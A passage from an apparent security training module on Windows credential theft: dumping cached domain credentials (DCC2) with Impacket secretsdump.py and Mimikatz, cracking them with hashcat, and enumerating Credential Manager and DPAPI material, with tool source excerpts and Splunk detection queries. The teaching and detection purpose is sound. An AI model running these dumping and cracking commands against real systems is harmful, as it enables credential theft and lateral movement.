      v12 = NlpDecryptCacheEntry(*a5, *a6);    // cached entry blob decryption
      CacheEntryByIndex = v12;

// <SNIP>
```

Once the blobs are retrieved and decrypted by `NlpGetCacheEntry`, they are returned via the `CacheEntryResult` output parameter and then passed to `MsvpCachePasswordsToCredential`, which packages them into a credential-object format that the rest of the MSV1_0 and CredIso pipeline can consume.

<div class="card bg-light">
  <div class="card-body">
    <p class="mb-0"><code>CredIso</code> is used here to wrap cached password material into a protected credential object that the NTLM/MSV1_0 pipeline can safely consume for offline logon validation. This module will cover Credential Guard later.</p>
  </div>
</div>

```cpp
// <SNIP>

if ( (int)NlpGetCacheEntry(
                      (struct PVOID *)Authentication,
                      0,
                      (struct PVOID *)&v391,
                      (struct PVOID *)&v390,
                      (struct _NETLOGON_VALIDATION_SAM_INFO4 **)&hMem,
                      (__int64)cachePasswords,
                      v374,
                      &v379,
                      &v373) < 0 )
          {

// <SNIP>

if ( !v328 )
            {
              MsvpCachePasswordsToCredential(cachePasswords, &v482);
              v65 = v481;
              v328 = v481;
              v482 = LocalhostNtLmCredIsoObj::IsoObj;
            }


// <SNIP>
```

---

Domain Cached Credentials use the `DCC2` (Domain Cached Credentials v2) hash format, also known as `MS-Cachev2`. While `DCC2` is not as directly useful as NTLM for Pass-the-Hash operations, it remains a valuable target for offline password cracking to recover the plaintext password.

![](images/module-342-043.png)

Common ways to obtain Domain Cached Credentials include:

* Impacket `secretsdump.py`: commonly used to extract credential material (including cached domain credentials, depending on access and the target scenario) via remote or offline techniques.

* Mimikatz `lsadump::cache`: commonly used to extract cached logon data from the local system by interacting with LSA-related data sources and presenting the cached entries in a usable form for analysis or cracking workflows.


# Cached Domain Credentials Attacks & Detections
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">For this section, you will need both the <code>ACADEMY-CATA-EMPWS</code> and <code>ACADEMY-CATA-AGROCORPDC</code> machines. Scroll to the bottom of the section and click "<code>Click here to spawn the target system!</code>". Then, connect to the target IP over RDP using the provided credentials. Most of the actions and commands from this point through the end of the section can be reproduced on the target system, giving you a clearer and more complete understanding of the topics covered.</p>
    </div>
</div>

<u>On the test VM, you can find the compiled sample program and tools at the following path:</u>

- **mimikatz.exe**: `C:\Users\jake\Desktop\mimikatz_trunk\x64\mimikatz.exe`
- **secretsdump.py**: `C:\Users\jake\Desktop\impacket-master\secretsdump.py`

---
## Impacket - `secretsdump.py`

Impacket `secretsdump.py` can recover [Cached Domain Credentials](https://attack.mitre.org/techniques/T1003/005/) (`DCC2` / `MS-Cachev2`) in two common ways: by parsing offline copies of the `SYSTEM` and `SECURITY` registry hives, or by extracting the same data remotely over RPC by reading the required registry locations on the target. In this example, we use the RPC approach to dump cached credentials from the workstation `ACADEMY-CATA-EMPWS`.

<div class="card bg-light">
  <div class="card-body">
    <p class="mb-0">
      In order to better observe “cached logon” behavior, you can temporarily prevent the host from reaching the Domain Controller (for example, by breaking DNS resolution or otherwise removing DC connectivity). You can run <code>secretsdump.py</code> either directly from Windows or from PwnBox, as long as you have valid credentials and network access to the target.
    </p>
  </div>
</div>

The command below authenticates to the target and instructs `secretsdump.py` to collect secrets over the network.

```shell
C:\Users\jake\Desktop\impacket-master\examples>python secretsdump.py AGROCORP/Administrator:Welcome1@10.129.240.249 -debug
Impacket v0.13.0 - Copyright Fortra, LLC and its affiliated companies

[+] Impacket Library Installation Path: C:\Users\jake\AppData\Local\Packages\PythonSoftwareFoundation.Python.3.13_qbz5n2kfra8p0\LocalCache\local-packages\Python313\site-packages\impacket
[*] Service RemoteRegistry is in stopped state
[*] Service RemoteRegistry is disabled, enabling it
[*] Starting service RemoteRegistry
[+] Retrieving class info for JD
[+] Retrieving class info for Skew1
[+] Retrieving class info for GBG
[+] Retrieving class info for Data
[*] Target system bootKey: 0x320cdcd2b22f936d6d4e0dc8d1cb531f
[+] Checking NoLMHash Policy
[+] LMHashes are NOT being stored
[+] Saving remote SAM database
[-] SAM hashes extraction failed: SAMHashes.__init__() got an unexpected keyword argument 'history'
[+] Saving remote SECURITY database
[*] Dumping cached domain logon information (domain/username:hash)
[+] Decrypting LSA Key
[+] Decrypting NL$KM
[+] Looking into NL$1
AGROCORP.LOCAL/Administrator:$DCC2$10240#Administrator#301b580314bb7beff0a896f8f9633143: (2026-04-23 23:43:40+00:00)
[+] Looking into NL$2
AGROCORP.LOCAL/jake:$DCC2$10240#jake#6205fb74c37b751ea45756e7e1bcc44f: (2026-04-24 23:06:48+00:00)
[+] Looking into NL$3

<SNIP>
```

`secretsdump.py` authenticates over SMB/RPC, starts the `RemoteRegistry` service, extracts the system `bootKey`, and uses it to decrypt LSA material in the `SECURITY` hive, including the `NL$KM` secret. With `NL$KM`, it decrypts `HKLM\SECURITY\Cache` entries (`NL$1`, `NL$2`, etc.) and outputs `MsCacheV2` (`$DCC2$`) hashes, not cleartext passwords.

Once you have a `DCC2` hash, you typically cannot use it directly for Pass-the-Hash like NTLM. In practice, the next step is offline cracking to recover the plaintext password. `hashcat` can be used to attempt a dictionary attack against the extracted `DCC2` hash, as show below.

```shell
hashcat -m 2100 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt

<SNIP>
$DCC2$10240#jake#6205fb74c37b751ea45756e7e1bcc44f:StrongPassword123
```

Impacket `secretsdump.py` remotely extracts credential material by reading and decrypting protected data sources such as registry hives. For cached domain credentials, it targets `HKLM\SECURITY\Cache` and decrypts entries using the LSA-derived keys (`LSA Key` and `NL$KM`).

Cached domain credential dumping in Impacket's [secretsdump.py](https://github.com/fortra/impacket/blob/master/impacket/examples/secretsdump.py) is implemented in the [dumpCachedHashes](https://github.com/fortra/impacket/blob/7fc084ad199bf5c2fb1c513544bee914117aab42/impacket/examples/secretsdump.py#L2093) function. At a high level, `dumpCachedHashes` enumerates the `HKLM\SECURITY\Cache` values using [self.enumValues()](https://github.com/fortra/impacket/blob/7fc084ad199bf5c2fb1c513544bee914117aab42/impacket/examples/secretsdump.py#L2101) and removes `NL$Control` because it is not a cached credential entry.

```python
def dumpCachedHashes(self):
    if self.__securityFile is None:
        # No SECURITY file provided
        return

    LOG.info('Dumping cached domain logon information (domain/username:hash)')

    # Let's first see if there are cached entries
    values = self.enumValues('\\Cache')
    if values is None:
        # No cache entries
        return
    try:
        # Remove unnecessary value
        values.remove(b'NL$Control')
    except:
        pass
```

Next, `dumpCachedHashes` retrieves the LSA secret key via [`self.__getLSASecretKey()`](https://github.com/fortra/impacket/blob/7fc084ad199bf5c2fb1c513544bee914117aab42/impacket/examples/secretsdump.py#L2122), then uses it to decrypt the `NL$KM` secret with [`self.__getNLKMSecret()`](https://github.com/fortra/impacket/blob/7fc084ad199bf5c2fb1c513544bee914117aab42/impacket/examples/secretsdump.py#L2123) . The `NL$KM` secret key is used to encrypt and decrypt cached credential entries under `HKLM\SECURITY\Cache`.

Once `NL$KM` is available, the function iterates through `NL$1`, `NL$2`, and so on, decrypts each record, and extracts the username, domain, timestamp, and encrypted hash material. On newer systems, the code follows the “Vista style” path, which uses AES-based decryption, and this is why you see the [decryptAES](https://github.com/fortra/impacket/blob/7fc084ad199bf5c2fb1c513544bee914117aab42/impacket/examples/secretsdump.py#L2394) branch when `self.__vistaStyle` is `True`.

```python
# <SNIP>

self.__getLSASecretKey()
self.__getNLKMSecret()

for value in values:
    LOG.debug('Looking into %s' % value.decode('utf-8'))
    record = NL_RECORD(self.getValue(ntpath.join('\\Cache', value.decode('utf-8'))))
    if record['IV'] != 16 * b'\x00':
        # if record['UserLength'] > 0:
        if record['Flags'] & 1 == 1:
            # Encrypted
            if self.__vistaStyle is True:
                plainText = self.__cryptoCommon.decryptAES(
                    self.__NKLMKey[16:32],
                    record['EncryptedData'],
                    record['IV']
                )
            else:
                plainText = self.__decryptHash(self.__NKLMKey, record['EncryptedData'], record['IV'])
                pass
        else:
            # Plain! Until we figure out what this is, we skip it
            # plainText = record['EncryptedData']
            continue

        encHash = plainText[:0x10]
        plainText = plainText[0x48:]
        userName = plainText[:record['UserLength']].decode('utf-16le')
        plainText = plainText[self.__pad(record['UserLength']) + self.__pad(record['DomainNameLength']):]
        domainLong = plainText[:self.__pad(record['DnsDomainNameLength'])].decode('utf-16le')
        timestamp = datetime.fromtimestamp(getUnixTime(record['LastWrite']), tz=timezone.utc)

        if self.__vistaStyle is True:
            answer = "%s/%s:$DCC2$%s#%s#%s: (%s)" % (
                domainLong,
                userName,
                iterationCount,
                userName,
                hexlify(encHash).decode('utf-8'),
                timestamp
            )
        else:
            answer = "%s/%s:%s:%s: (%s)" % (
                domainLong,
                userName,
                hexlify(encHash).decode('utf-8'),
                userName,
                timestamp
            )

        self.__cachedItems.append(answer)
        self.__perSecretCallback(LSASecrets.SECRET_TYPE.LSA_HASHED, answer)

# <SNIP>
```

---

## Mimikatz `lsadump::cache` module

If you have code execution on the target, commonly as `NT AUTHORITY\SYSTEM`, Mimikatz can dump cached domain credentials locally with `lsadump::cache`. 

In this context, Mimikatz `lsadump::cache` locally extracts cached credential entries from the system by retrieving the LSA-related keys, decrypting `NL$KM`, and then decrypting the `NL$*` cache values to print `MS-Cachev2` (`DCC2`) material.

```shell
C:\Users\Administrator\Desktop\mimikatz_trunk\x64>whoami
nt authority\system

C:\Users\Administrator\Desktop\mimikatz_trunk\x64>mimikatz.exe

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz # lsadump::cache
Domain : EMP-WS-01
SysKey : 320cdcd2b22f936d6d4e0dc8d1cb531f

Local name : EMP-WS-01 ( S-1-5-21-2712802632-2324259492-1677155984 )
Domain name : AGROCORP ( S-1-5-21-4252745326-2731605998-2328455067 )
Domain FQDN : AGROCORP.local

Policy subsystem is : 1.18
LSA Key(s) : 1, default {ed426366-7d73-05c7-bf42-f102f126fc9e}
   {ed426366-7d73-05c7-bf42-f102f126fc9e} 8d215eeb8146c42bff188c690930fadac2b9a5a3545bebf8f32353eaca6e04b4

* Iteration is set to default (10240)

[NL$1 - 3/13/2026 1:29:46 AM]
RID       : 000001f4 (500)
User      : AGROCORP\Administrator
MsCacheV2 : 301b580314bb7beff0a896f8f9633143

[NL$2 - 3/9/2026 5:43:34 AM]
RID       : 000003ea (1002)
User      : AGROCORP\jake
MsCacheV2 : 3938050678760a5a0d3dc3f04f57cb32

<SNIP>
```

Internally, `lsadump::cache` is implemented in the [kuhl_m_lsadump_cache](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/kuhl_m_lsadump.c#L98-L102) function, which calls [kuhl_m_lsadump_secretsOrCache](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/kuhl_m_lsadump.c#L103) with cache mode enabled. Conceptually, this mirrors how `lsadump::secrets` works, but it switches to the cache-specific code path.

```c
NTSTATUS kuhl_m_lsadump_cache(int argc, wchar_t * argv[])
{
    return kuhl_m_lsadump_secretsOrCache(argc, argv, FALSE);
}
```

The main difference is that when [kuhl_m_lsadump_getLsaKeyAndSecrets](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/kuhl_m_lsadump.c#L600) runs, it calls [kuhl_m_lsadump_getNLKMSecretAndCache](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/kuhl_m_lsadump.c#L680) instead of `kuhl_m_lsadump_getSecrets`. This is the point where Mimikatz pivots from “dump secrets” logic to “decrypt `NL$KM` and cached entries” logic.

```c
// <SNIP>

if(nt6keysStream || nt5key)
{
    if(secretsOrCache)
        kuhl_m_lsadump_getSecrets(hSecurity, hPolicy, hSystem, hSystemBase, nt6keysStream, nt5key);
    else
        kuhl_m_lsadump_getNLKMSecretAndCache(hSecurity, hPolicy, hSecurityBase, nt6keysStream, nt5key, pCacheData);
}
kull_m_registry_RegCloseKey(hSecurity, hPolicy);

// <SNIP>
```

`kuhl_m_lsadump_getNLKMSecretAndCache` first decrypts `NL$KM` via `kuhl_m_lsadump_decryptSecret` and retrieves `NL$IterationCount`. The iteration count affects the cost of cracking because it indicates how many iterations are used when deriving the `DCC2` value (the default shown here is `10240`).

```c
BOOL kuhl_m_lsadump_getNLKMSecretAndCache(IN PKULL_M_REGISTRY_HANDLE hSecurity, IN HKEY hPolicyBase, IN HKEY hSecurityBase, PNT6_SYSTEM_KEYS lsaKeysStream, PNT5_SYSTEM_KEY lsaKeyUnique, IN PKUHL_LSADUMP_DCC_CACHE_DATA pCacheData)
{
    BOOL status = FALSE, hashStatus;
    HKEY hCache;
    DWORD i, iter = 10240, szNLKM, type, nbValues, szMaxValueNameLen, szMaxValueLen, szSecretName, szSecret, szNeeded, s1;
    PVOID pNLKM;
    wchar_t * secretName;
    PMSCACHE_ENTRY pMsCacheEntry;
    NTSTATUS nStatus;
    BYTE digest[MD5_DIGEST_LENGTH];
    DATA_KEY key = {MD5_DIGEST_LENGTH, MD5_DIGEST_LENGTH, digest};
    CRYPT_BUFFER data;
    LSA_UNICODE_STRING usr;

    if(kuhl_m_lsadump_decryptSecret(hSecurity, hPolicyBase, L"Secrets\\NL$KM\\CurrVal", lsaKeysStream, lsaKeyUnique, &pNLKM, &szNLKM))
    {
        if(kull_m_registry_RegOpenKeyEx(hSecurity, hSecurityBase, L"Cache", 0, KEY_READ | (pCacheData ? (pCacheData->username ? KEY_WRITE : 0) : 0), &hCache))
        {
            if(lsaKeysStream)
            {
                kprintf(L"\n");
                if(kull_m_registry_RegQueryValueEx(hSecurity, hCache, L"NL$IterationCount", NULL, NULL, (LPBYTE) &i, &szNeeded))
                {
                    iter = (i > 10240) ? (i & ~0x3ff) : (i << 10);
                    kprintf(L"* NL$IterationCount is %u, %u real iteration(s)\n", i, iter);
                    if(!i)
                        kprintf(L"* DCC1 mode !\n");
                }
                else kprintf(L"* Iteration is set to default (10240)\n");
            }

            // <SNIP>
        }
    }
}
```

After that, the same function enumerates the cached entries under `Cache`, skips non-credential values such as `NL$Control` and `NL$IterationCount`, checks whether the entry is encrypted (`flags & 1`), and decrypts the credential blob using the decrypted `NL$KM` key. Once decrypted, Mimikatz prints the username and `MsCacheV2` value, which corresponds to the `DCC2` hash you can later feed to offline cracking tools.

```c
if(kull_m_registry_RegQueryInfoKey(hSecurity, hCache, NULL, NULL, NULL, NULL, NULL, NULL, &nbValues, &szMaxValueNameLen, &szMaxValueLen, NULL, NULL))
{
    szMaxValueNameLen++;
    if(secretName = (wchar_t *) LocalAlloc(LPTR, (szMaxValueNameLen + 1) * sizeof(wchar_t)))
    {
        if(pMsCacheEntry = (PMSCACHE_ENTRY) LocalAlloc(LPTR, szMaxValueLen))
        {
            for(i = 0; i < nbValues; i++)
            {
                szSecretName = szMaxValueNameLen;
                szSecret = szMaxValueLen;
                if(kull_m_registry_RegEnumValue(hSecurity, hCache, i, secretName, &szSecretName, NULL, &type, (LPBYTE) pMsCacheEntry, &szSecret))
                {
                    if((_wcsnicmp(secretName, L"NL$Control", 10) == 0) || (_wcsnicmp(secretName, L"NL$IterationCount", 17) == 0) || !(pMsCacheEntry->flags & 1))
                        continue;

                    kprintf(L"\n[%s - ", secretName);
                    kull_m_string_displayLocalFileTime(&pMsCacheEntry->lastWrite);
                    kprintf(L"]\nRID       : %08x (%u)\n", pMsCacheEntry->userId, pMsCacheEntry->userId);

                    s1 = szSecret - FIELD_OFFSET(MSCACHE_ENTRY, enc_data);
                    if(lsaKeysStream) // NT 6
                    {
                        if(kull_m_crypto_aesCTSEncryptDecrypt(CALG_AES_128, pMsCacheEntry->enc_data, s1, pNLKM, AES_128_KEY_SIZE, pMsCacheEntry->iv, FALSE))
                        {
                            kuhl_m_lsadump_printMsCache(pMsCacheEntry, '2');
                            usr.Length = usr.MaximumLength = pMsCacheEntry->szUserName;
                            usr.Buffer = (PWSTR) ((PBYTE) pMsCacheEntry->enc_data + sizeof(MSCACHE_DATA));

                            if(pCacheData->hProv && ((PMSCACHE_DATA) pMsCacheEntry->enc_data)->szSC)
                                kuhl_m_lsadump_decryptSCCache(pMsCacheEntry->enc_data + (s1 - ((PMSCACHE_DATA) pMsCacheEntry->enc_data)->szSC), ((PMSCACHE_DATA) pMsCacheEntry->enc_data)->szSC, pCacheData->hProv, pCacheData->keySpec);

                            if(pCacheData && pCacheData->username && (_wcsnicmp(pCacheData->username, usr.Buffer, usr.Length / sizeof(wchar_t)) == 0))
                            {
                                kprintf(L"> User cache replace mode (2)!\n");
                                if(pCacheData->isNtlm)
                                    hashStatus = NT_SUCCESS(kull_m_crypto_get_dcc(((PMSCACHE_DATA) pMsCacheEntry->enc_data)->mshashdata, pCacheData->ntlm, &usr, iter));
                                else if(pCacheData->isDCC)
                                {
                                    hashStatus = TRUE;
                                    RtlCopyMemory(((PMSCACHE_DATA) pMsCacheEntry->enc_data)->mshashdata, pCacheData->dcc, LM_NTLM_HASH_LENGTH);
                                }
                            }
                        }
                    }
                }
            }
        }
    }
}
```

---
### Cached Domain Credentials Attack Detection (Informational)

As with LSA Secrets detection, you can rely on Security Event ID `4656` to identify registry access to the keys involved in cached domain credentials. Keep in mind that many cached credential dumping techniques also require retrieving the `NL$KM` secret, so detections focused on LSA Secrets access can provide additional coverage.

This technique can be tested as follows by dumping cached domain credentials with Mimikatz:

```shell
C:\Users\jake\Desktop\mimikatz_trunk\x64>whoami
nt authority\system

C:\Users\jake\Desktop\mimikatz_trunk\x64>mimikatz.exe

mimikatz # lsadump::cache
Domain : EMP-WS-01
SysKey : 320cdcd2b22f936d6d4e0dc8d1cb531f

<SNIP>

* Iteration is set to default (10240)

[NL$1 - 4/23/2026 4:43:40 PM]
RID       : 000001f4 (500)
User      : AGROCORP\Administrator
MsCacheV2 : 301b580314bb7beff0a896f8f9633143

[NL$2 - 4/24/2026 4:06:48 PM]
RID       : 000003ea (1002)
User      : AGROCORP\jake
MsCacheV2 : 6205fb74c37b751ea45756e7e1bcc44f

<SNIP>
```

#### `NL$KM` Secret Key Registry Access

The query below is designed to detect access to the `NL$KM` secret under the LSA Secrets registry path. The `NL$KM` secret is required to decrypt cached domain credentials stored under `HKLM\SECURITY\Cache`.

```spl
index=main source="WinEventLog:Security" EventCode=4656 TaskCategory=Registry Object_Name="\\REGISTRY\\MACHINE\\SECURITY\\Policy\\Secrets\\NL$KM\\*"
| table _time, ComputerName, Account_Name, Process_ID, Process_Name, Access_Mask, Object_Name
```

![](images/module-342-044.png)

#### Cached Credentials Registry Access

This query detects access to `\\REGISTRY\\MACHINE\\SECURITY\\Cache`, where Windows stores cached domain credential entries (`NL$*` values).

```spl
index=main source="WinEventLog:Security" EventCode=4656 TaskCategory=Registry Object_Name="\\REGISTRY\\MACHINE\\SECURITY\\Cache\\*"
| table _time, ComputerName, Account_Name, Process_ID, Process_Name, Access_Mask, Object_Name
```

![](images/module-342-045.png)


# Windows Credential Manager / DPAPI Attacks
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">For this section, you will need the <code>ACADEMY-CATA-CREDACCESS1</code> machine. Scroll to the bottom of the section and click "<code>Click here to spawn the target system!</code>". Then, connect to the target IP over RDP using the provided credentials. Most of the actions and commands from this point through the end of the section can be reproduced on the target system, giving you a clearer and more complete understanding of the topics covered.</p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **SharpDPAPI.exe**: `C:\Users\Administrator\Desktop\Tools\SharpDPAPI.exe`
- **mimikatz.exe**: `C:\Users\Administrator\Desktop\mimikatz_trunk\x64\mimikatz.exe`
- **dpapi.py**: `C:\Users\Administrator\Desktop\impacket-master\examples\dpapi.py`

---
## The Windows Credential Manager

[Windows Credential Manager](https://attack.mitre.org/techniques/T1555/004/) stores credentials for signing in to websites, applications, and devices in Credential Lockers (formerly Windows Vault). To protect these secrets at rest, it relies on the [Windows Data Protection API (DPAPI)](https://en.wikipedia.org/wiki/Data_Protection_API), a built-in cryptographic service that lets applications encrypt and decrypt sensitive data without managing long-term encryption keys themselves. In a typical user-protection scenario, DPAPI encrypts credential data using a per-user DPAPI master key; that master key is stored on disk in the user profile and is itself protected so that it can only be unlocked when Windows can authenticate the user, which is why it is often described as being “derived from” or “tied to” the user’s password hash. In practice, the password-derived material is primarily used to protect access to the master key, and once the master key is unlocked, Windows can transparently decrypt the Credential Manager blobs for that user (with additional enterprise recovery mechanisms possible in domain environments).

![](images/module-342-046.png)
  
To enumerate credentials managed by Windows Credential Manager, we can use `vaultcmd.exe`. This is a native Windows utility that interfaces with the Credential Locker and exposes a command-line workflow for listing stored entries without requiring any third-party tooling.

```shell
C:\Users\Administrator>vaultcmd /listcreds:"Windows Credentials" /all
Credentials in vault: Windows Credentials

Credential schema: Windows Domain Password Credential
Resource: Domain:target=TERMSRV/DC01.corp.local
Identity: CORP\jake
Hidden: No
Roaming: No
Property (schema element id,value): (100,3)
```

Credential Manager entries are stored as DPAPI-encrypted blobs on disk. In practice, you will typically find RDP and SMB share-related credentials under `C:\Users\[Username]\AppData\Local\Microsoft\Credentials`, while web and application secrets are commonly stored under `C:\Users\[Username]\AppData\Local\Microsoft\Vault`. Access to these files alone is not sufficient to recover plaintext credentials, but it is often the first step in identifying high-value DPAPI-protected material.

```powershell
PS C:\Users\Administrator\Desktop\impacket-master\examples> Get-ChildItem -Hidden "C:\Users\jake\AppData\Local\Microsoft\Credentials"


    Directory: C:\Users\jake\AppData\Local\Microsoft\Credentials


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a-hs-          4/9/2026   4:55 AM          11068 DFBE70A7E5CC19A398EBF1B96859CE5D
```

Decrypting these blobs ultimately depends on DPAPI master keys. These master keys are stored in the user profile under `AppData\Roaming\Microsoft\Protect\<UserSID>`, alongside additional metadata that DPAPI uses to manage key selection and key history. From an attacker’s perspective, this directory is critical because it ties the on-disk credential blobs to the cryptographic material required to unlock them.

```shell
C:\>dir "C:\Users\jake\AppData\Roaming\Microsoft\Protect" /a /s
 Volume in drive C has no label.
 Volume Serial Number is 1CE9-1AB3

 Directory of C:\Users\jake\AppData\Roaming\Microsoft\Protect

04/09/2026  04:55 AM    <DIR>          .
04/09/2026  04:55 AM    <DIR>          ..
04/09/2026  04:55 AM                24 CREDHIST
04/09/2026  04:55 AM    <DIR>          S-1-5-21-1635562852-2158749973-1976742013-5603
04/09/2026  04:55 AM                76 SYNCHIST
               2 File(s)            100 bytes

 Directory of C:\Users\jake\AppData\Roaming\Microsoft\Protect\S-1-5-21-1635562852-2158749973-1976742013-5603

04/09/2026  04:55 AM    <DIR>          .
04/09/2026  04:55 AM    <DIR>          ..
04/09/2026  04:55 AM               740 6e239a98-3872-4fe2-ac04-647af384adb3
04/09/2026  04:55 AM               900 BK-CORP
04/09/2026  04:55 AM                24 Preferred
               3 File(s)          1,664 bytes

     Total Files Listed:
               5 File(s)          1,764 bytes
               5 Dir(s)  24,435,732,480 bytes free
```

Once collected, master keys can be decrypted using material derived from the user’s credentials, most commonly the user’s NTLM password hash. In domain environments, master key decryption can also be performed using a domain DPAPI backup key, which is particularly relevant when the user’s password has been reset and the original password-derived material is no longer available.

Domain DPAPI backup keys (`BCKUPKEY`) reside on domain controllers and are used to recover DPAPI-protected secrets in scenarios where standard user-based decryption paths fail, such as after a domain user password reset. This is why DPAPI backup key access is a highly sensitive capability in Active Directory environments.

![](images/module-342-047.png)

For local (non-domain) users, DPAPI additionally maintains the `C:\Users\[User]\AppData\Roaming\Microsoft\Protect\CREDHIST` file, which tracks password history material. When the user changes their password, DPAPI stores the new derived value and uses it to protect the previous one, enabling access to older DPAPI-protected data created before the password change.

```shell
C:\> dir "C:\Users\jake\AppData\Roaming\Microsoft\Protect\CREDHIST" /a /s
 Volume in drive C has no label.
 Volume Serial Number is 1CE9-1AB3

 Directory of C:\Users\jake\AppData\Roaming\Microsoft\Protect

04/09/2026  04:55 AM                24 CREDHIST
               1 File(s)             24 bytes
```

All of this makes Windows Credential Manager data, DPAPI blobs, and especially DPAPI master keys attractive targets for adversaries attempting to extract credentials for persistence or lateral movement. In practice, attackers typically rely on specialized tooling that automates the collection, parsing, and decryption of DPAPI-protected artifacts by operating either directly against files on disk or by extracting key material from process memory.

Common tools used to retrieve credentials from Credential Manager or other DPAPI-protected data include:

* [Mimikatz](https://github.com/gentilkiwi/mimikatz): an in-memory post-exploitation tool that can extract DPAPI-related secrets by interacting with the target system at runtime, including pulling DPAPI master keys from `lsass.exe` memory via modules such as `sekurlsa::dpapi`, which is often the fastest path when sufficient privileges are available.

* [Impacket's `dpapi.py`](https://github.com/fortra/impacket/blob/master/examples/dpapi.py): a Python-based, file-oriented approach that focuses on offline decryption workflows. It is commonly used to parse DPAPI blobs, master key files, and related artifacts collected from disk, and then attempt decryption using known password hashes, cleartext passwords, or DPAPI backup keys.

* [SharpDPAPI](https://github.com/GhostPack/SharpDPAPI): a .NET toolset designed specifically for DPAPI operations. It automates the enumeration and decryption of DPAPI-protected data by parsing common artifact locations, resolving master key relationships, and performing decryption when the required key material is provided or can be derived.

* [SharpChrome](https://docs.specterops.io/ghostpack-docs/SharpDPAPI-mdx/sharpchrome-overview): SharpChrome is a specialized .NET tool that targets Chromium-based artifacts. It extracts and decrypts Chrome credentials by first recovering the browser’s encryption key (typically from `Local State` via DPAPI), and then using that key to decrypt stored secrets such as saved logins from `Login Data`.


---
## Windows Data Protection Application Programming Interface (DPAPI)

[DPAPI](https://learn.microsoft.com/en-us/windows/win32/seccng/cng-dpapi) is part of CryptoAPI and was intended for developers who knew very little about using cryptography. DPAPI consists of two functions, [CryptProtectData](https://learn.microsoft.com/en-us/windows/win32/api/dpapi/nf-dpapi-cryptprotectdata) and [CryptUnprotectData](https://learn.microsoft.com/en-us/windows/win32/api/dpapi/nf-dpapi-cryptunprotectdata).   

```c
DPAPI_IMP BOOL CryptProtectData(
  [in]           DATA_BLOB                 *pDataIn,
  [in, optional] LPCWSTR                   szDataDescr,
  [in, optional] DATA_BLOB                 *pOptionalEntropy,
  [in]           PVOID                     pvReserved,
  [in, optional] CRYPTPROTECT_PROMPTSTRUCT *pPromptStruct,
  [in]           DWORD                     dwFlags,
  [out]          DATA_BLOB                 *pDataOut
);
```

- `DATA_BLOB` contains the plaintext data that you want to encrypt.
- `LPCWSTR` is an optional Unicode string used as a description for the data.
- The second `DATA_BLOB` is optional entropy (salt) that can be mixed into the DPAPI operation, and Windows may use generated pseudo-random data as salt in some credential storage scenarios.
- `PVOID` is reserved for future use and must be set to `NULL`.
- `CRYPTPROTECT_PROMPTSTRUCT` is optional and defines the prompt and UI behavior if user interaction is required during encryption.
- `DWORD` specifies optional protection flags that control how the data is protected.
- The final `DATA_BLOB` receives the resulting encrypted data returned by the API.

  
Whenever an application needs to encrypt sensitive data, it calls the DPAPI function `CryptProtectData`, which performs data encryption and returns the [DATA_BLOB](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/legacy/aa381414(v=vs.85)) structure. To decrypt data, the application calls the DPAPI function `CryptUnprotectData`. Internally, for encryption and decryption, DPAPI uses a master key that is derived from the user's password.

<div style="text-align: center;">
	![](images/module-342-048.png)
</div><br>

---

### Mimikatz

Like `vaultcmd.exe`, Mimikatz provides the `vault::list` command, which enumerates stored Windows Vault entries.

```shell
C:\Users\Administrator\Desktop\mimikatz_trunk\x64>mimikatz.exe

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz # vault::list

Vault : {4bf4c442-9b8a-41a0-b380-dd4a704ddb28}
        Name       : Web Credentials
        Path       : C:\Users\Administrator\AppData\Local\Microsoft\Vault\4BF4C442-9B8A-41A0-B380-DD4A704DDB28
        Items (0)

Vault : {77bc582b-f0a6-4e15-4e80-61736b6f3b29}
        Name       : Windows Credentials
        Path       : C:\Users\Administrator\AppData\Local\Microsoft\Vault
        Items (3)
          0.    (null)
                Type            : {3e0e35be-1b77-43e7-b873-aed901b6275b}
                LastWritten     : 4/10/2026 8:09:53 AM
                Flags           : 00000000
                Ressource       : [STRING] Domain:target=TERMSRV/DC01.corp.local
                Identity        : [STRING] CORP\jake
                Authenticator   :
                PackageSid      :
                *Authenticator* : [BYTE*]

                *** Domain Password ***

          1.    (null)
                Type            : {3e0e35be-1b77-43e7-b873-aed901b6275b}
                LastWritten     : 4/16/2026 6:20:11 AM
                Flags           : 00000000
                Ressource       : [STRING] Domain:target=hr-panel.intranet.corp.net
                Identity        : [STRING] admin
                Authenticator   :
                PackageSid      :
                *Authenticator* : [BYTE*]

                *** Domain Password ***

          2.    (null)
                Type            : {3e0e35be-1b77-43e7-b873-aed901b6275b}
                LastWritten     : 4/16/2026 6:16:43 AM
                Flags           : 00000000
                Ressource       : [STRING] Domain:target=internal-panel.corp.net
                Identity        : [STRING] admin
                Authenticator   :
                PackageSid      :
                *Authenticator* : [BYTE*]

                *** Domain Password ***
```

